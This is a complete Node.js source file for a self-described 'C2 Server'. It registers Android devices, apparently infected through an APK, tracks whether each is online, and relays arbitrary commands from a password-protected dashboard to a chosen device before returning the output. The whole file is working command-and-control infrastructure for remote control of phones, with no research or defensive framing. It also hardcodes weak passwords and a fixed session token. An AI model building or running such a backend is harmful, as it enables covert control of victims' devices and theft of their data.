const express = require('express');
const http = require('http');
const { Server } = require('socket.io');
const path = require('path');

const app = express();
const server = http.createServer(app);
const io = new Server(server, { cors: { origin: "*" }, pingTimeout: 60000, pingInterval: 25000 });

const PORT = process.env.PORT || 3000;
const DEVICE_PASSWORD = "c2pass2026";
const DASHBOARD_PASSWORD = "admin123";

app.use(express.static(path.join(__dirname, 'public')));
app.use(express.json());

// Login endpoint
app.post('/api/login', (req, res) => {
    if (req.body.password === DASHBOARD_PASSWORD) res.json({ success: true, token: 'c2-session-token' });
    else res.status(401).json({ success: false });
});

const devices = new Map(); // socketId -> { id, model, android, online, lastSeen }
const outputHistory = [];

io.on('connection', (socket) => {
    console.log(`[+] Connected: ${socket.id}`);

    // Device registration (from APK)
    socket.on('register_device', (data) => {
        if (data.password !== DEVICE_PASSWORD) { socket.emit('auth_failed'); return socket.disconnect(); }
        devices.set(socket.id, {
            id: socket.id, model: data.model || 'Unknown', android: data.version || '?',
            online: true, lastSeen: Date.now()
        });
        io.emit('device_update', Array.from(devices.values()));
        console.log(`[+] Device: ${data.model} (${socket.id})`);
    });

    // Send command from dashboard to device
    socket.on('exec_cmd', (data) => {
        io.to(data.targetId).emit('run_cmd', { command: data.command, args: data.args || '' });
        outputHistory.push({ deviceId: data.targetId, output: `[>] Command sent: ${data.command} ${data.args}` });
        io.emit('new_output', { deviceId: data.targetId, output: `[>] Command sent: ${data.command} ${data.args}` });
    });

    // Relay output from device to dashboard
    socket.on('cmd_result', (data) => {
        io.emit('new_output', { deviceId: socket.id, output: data.output });
    });

    // Heartbeat to keep device alive
    socket.on('ping_heartbeat', () => {
        if (devices.has(socket.id)) devices.get(socket.id).lastSeen = Date.now();
    });

    socket.on('disconnect', () => {
        if (devices.has(socket.id)) {
            devices.get(socket.id).online = false;
            io.emit('device_update', Array.from(devices.values()));
        }
        console.log(`[-] Disconnected: ${socket.id}`);
    });
});

// Cleanup offline devices every 30s
setInterval(() => {
    devices.forEach((d, id) => {
        if (d.online && Date.now() - d.lastSeen > 60000) {
            d.online = false;
            io.emit('device_update', Array.from(devices.values()));
        }
    });
}, 30000);

server.listen(PORT, () => console.log(`🚀 C2 Server running on port ${PORT}`));
